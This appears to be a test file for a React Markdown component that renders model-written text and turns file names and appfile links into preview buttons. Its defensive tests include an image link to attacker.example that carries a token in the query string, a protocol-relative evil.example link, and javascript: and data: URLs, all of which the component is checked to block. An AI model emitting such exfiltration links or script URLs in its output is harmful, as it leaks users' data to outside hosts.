// SPDX-License-Identifier: Apache-2.0

import { afterEach, describe, it, expect } from "bun:test";
import { act } from "react";
import { createRoot, type Root } from "react-dom/client";
import { renderToStaticMarkup } from "react-dom/server";
import {
  TranscriptFilesContext,
  transcriptFilesOf,
  type TranscriptFile,
} from "@appstrate/ui/transcript/transcript-files";
import {
  elementsOf,
  installPlainDocument,
  propsOf,
} from "../../../../../packages/ui/test/plain-document.ts";
import i18n, { i18nReady } from "../../i18n.ts";
import { Markdown } from "../markdown-impl";

const container = installPlainDocument();
await i18nReady;
await i18n.loadNamespaces("chat");

const html = (text: string, noRemoteImages = true) =>
  renderToStaticMarkup(
    <Markdown prose="prose" noRemoteImages={noRemoteImages}>
      {text}
    </Markdown>,
  );

describe("Markdown of a text a model wrote", () => {
  it("loads no remote image: it is a link to it", () => {
    const out = html("![secret](https://attacker.example/?d=token)");
    expect(out).not.toContain("<img");
    expect(out).toContain('href="https://attacker.example/?d=token"');
    expect(out).toContain('rel="noopener noreferrer"');
    expect(out).toContain(">secret<");
  });

  it("keeps an image where nothing says it came from a model", () => {
    expect(html("![a](https://x.example/a.png)", false)).toContain("<img");
  });

  it("opens a protocol-relative link outside the app, without opener", () => {
    const out = html("[x](//evil.example/p)");
    expect(out).toContain('target="_blank"');
    expect(out).toContain('rel="noopener noreferrer"');
  });

  it("draws an image inside a link as its text: no link nested in the link", () => {
    const out = html("[![badge](https://img.example/b.png)](https://site.example/)");
    expect(out.match(/<a /g)?.length).toBe(1);
    expect(out).toContain('href="https://site.example/"');
    expect(out).not.toContain("https://img.example/b.png");
    expect(out).toContain(">badge<");
  });

  it("puts none of react-markdown's own props on the link", () => {
    expect(html("[x](https://site.example/)")).not.toContain("node=");
  });

  it("opens a page of the app in a new tab too, and follows an anchor in place", () => {
    expect(html("[run](/runs/run_1)")).toContain('href="/runs/run_1" target="_blank"');
    expect(html("[note](#note)")).not.toContain("target=");
    // Elsewhere, a path of the app stays in its tab.
    expect(html("[run](/runs/run_1)", false)).not.toContain("target=");
  });

  it("breaks the line where the text does", () => {
    expect(html("Bonjour\nPierre")).toContain("Bonjour<br/>\nPierre");
  });

  it("draws a text nested past reason, its depths as they are written", () => {
    const out = html(`${">".repeat(3000)} fin`);
    expect(out).toContain("fin");
    expect(out.match(/<blockquote>/g)!.length).toBeLessThan(200);
  });
});

const NEW = { id: "file_report_new", name: "report.md", spaceId: "spc_b" };
const OLD = { id: "file_report_old", name: "report.md", spaceId: "spc_a" };
const NOTES = { id: "file_notes_001", name: "mes notes.md", spaceId: "spc_a" };
const FILES: TranscriptFile[] = [NEW, NOTES, OLD];

/** A text beside the files of its thread; `null` for a reader of none. */
const beside = (
  text: string,
  files: readonly TranscriptFile[] | null = FILES,
  open: (file: TranscriptFile) => void = () => {},
) => (
  <TranscriptFilesContext value={files && transcriptFilesOf(files, open)}>
    <Markdown prose="prose" noRemoteImages>
      {text}
    </Markdown>
  </TranscriptFilesContext>
);
const drawn = (...given: Parameters<typeof beside>) =>
  renderToStaticMarkup(beside(...given)).replace(/^<div[^>]*>|<\/div>$/g, "");

describe("a file's name in a text", () => {
  it("is a button said by its own text, still inline code", () => {
    const out = drawn("Voir `report.md`.");
    expect(out).toMatch(
      /^<p>Voir <button type="button" title="Aperçu de report\.md"[^>]*><code>report\.md<\/code><\/button>\.<\/p>$/,
    );
    expect(out).not.toContain("aria-label");
  });

  it("reads as the text around it, underlined on every pointer", () => {
    for (const text of ["Voir `report.md`.", `Voir [le rapport](appfile://${NEW.id}).`]) {
      const classes = drawn(text)
        .match(/<button[^>]* class="([^"]*)"/)![1]!
        .split(" ");
      expect(classes).toEqual(
        expect.arrayContaining([
          "inline-block",
          "max-w-full",
          "text-[length:inherit]",
          "leading-[inherit]",
          "underline",
        ]),
      );
      expect(classes.filter((name) => name.startsWith("desktop-pointer:"))).toEqual([]);
    }
  });

  it("stays code when it is a path, a command or an unknown name", () => {
    for (const text of ["/workspace/audit/report.md", "cat report.md", "other.md"]) {
      expect(drawn(`Voir \`${text}\`.`)).toBe(`<p>Voir <code>${text}</code>.</p>`);
    }
  });

  it("stays plain outside code and in a code block", () => {
    expect(drawn("Voir report.md, **report.md**.")).not.toContain("<button");
    for (const block of ["```\nreport.md\n```", "```md\nreport.md\n```", "    report.md"]) {
      expect(drawn(block)).toContain("<pre");
      expect(drawn(block)).not.toContain("<button");
    }
  });

  it("is plain code for a reader of no file", () => {
    expect(drawn("Voir `report.md`.", null)).toBe("<p>Voir <code>report.md</code>.</p>");
  });

  it("becomes a button once its closing backtick is written, never on the name's first letters", () => {
    // `report.md` is a file, and so is what is written of it at one point.
    const files = [...FILES, { id: "file_prefix_01", name: "report" }];
    const text = "Voir `report.md` puis";
    const closed = text.indexOf("` ") + 1;
    for (let length = 1; length <= text.length; length++) {
      expect(drawn(text.slice(0, length), files).includes("<button")).toBe(length >= closed);
    }
  });
});

describe("a link to a file's address", () => {
  it("is a button said by its own text", () => {
    const out = drawn(`[le rapport](appfile://${NEW.id})`);
    expect(out).toMatch(/^<p><button type="button" title="Aperçu de report\.md"/);
    expect(out).toContain(">le rapport</button>");
    expect(out).not.toContain("aria-label");
    expect(out).not.toContain("appfile:");
  });

  it("holds no control of its own: a file's name or an image in a link", () => {
    const out = drawn(
      `[\`report.md\` ![vue](https://a.example/i.png)](appfile://${NEW.id}) [\`report.md\`](https://a.example/)`,
    );
    expect(out.match(/<button/g)).toHaveLength(1);
    expect(out.match(/<a /g)).toHaveLength(1);
  });

  it("without a text, is named after its file, and nothing when the list does not hold it", () => {
    for (const blank of ["", " "]) {
      expect(drawn(`[${blank}](appfile://${NEW.id})`)).toContain(">report.md</button>");
      expect(drawn(`Voir [${blank}](appfile://file_elsewhere).`)).toBe("<p>Voir .</p>");
    }
    expect(drawn(`Voir [](appfile://${NEW.id}).`, null)).toBe("<p>Voir .</p>");
  });

  it("is its text for a reader of no file", () => {
    expect(drawn(`[le rapport](appfile://${NEW.id})`, null)).toBe("<p>le rapport</p>");
  });

  it("lets no other address through: a script, data, a malformed or an image's file address", () => {
    for (const url of [
      "javascript:alert(1)",
      "data:text/html,x",
      "appfile://file_x",
      `appfile://${NEW.id}/../x`,
      `appfile:javascript:${NEW.id}`,
      `APPFILE://${NEW.id}`,
    ]) {
      expect(drawn(`[lien](${url})`)).toBe("<p>lien</p>");
    }
    expect(drawn(`![vue](appfile://${NEW.id})`)).toBe("<p><span>vue</span></p>");
    expect(drawn("[site](https://a.example/)")).toContain('href="https://a.example/"');
  });
});

describe("opening a file from a text", () => {
  let root: Root | undefined;
  afterEach(async () => {
    await act(async () => root?.unmount());
  });

  const mount = async (node: React.ReactNode) => {
    const at = container();
    root = createRoot(at);
    await act(async () => root!.render(node));
    return () => elementsOf(at).filter(({ tagName }) => tagName === "BUTTON");
  };
  const opened = async (text: string) => {
    const targets: TranscriptFile[] = [];
    const buttons = await mount(beside(text, FILES, (file) => targets.push(file)));
    propsOf(buttons()[0]!).onClick();
    return targets;
  };

  it("hands over the most recent file of that name, with its space", async () => {
    expect(await opened("Voir `report.md`.")).toEqual([NEW]);
  });

  it("hands over the listed file a link names", async () => {
    expect(await opened(`[l'ancien](appfile://${OLD.id})`)).toEqual([OLD]);
  });

  it("hands over a file the list does not hold by its id, under the link's text", async () => {
    expect(await opened("[un vieux rapport](appfile://file_elsewhere)")).toEqual([
      { id: "file_elsewhere", name: "un vieux rapport" },
    ]);
  });

  it("turns a name into a button as its file joins the list", async () => {
    const buttons = await mount(beside("Voir `report.md`.", []));
    expect(buttons()).toHaveLength(0);
    await act(async () => root!.render(beside("Voir `report.md`.")));
    expect(buttons()).toHaveLength(1);
  });
});
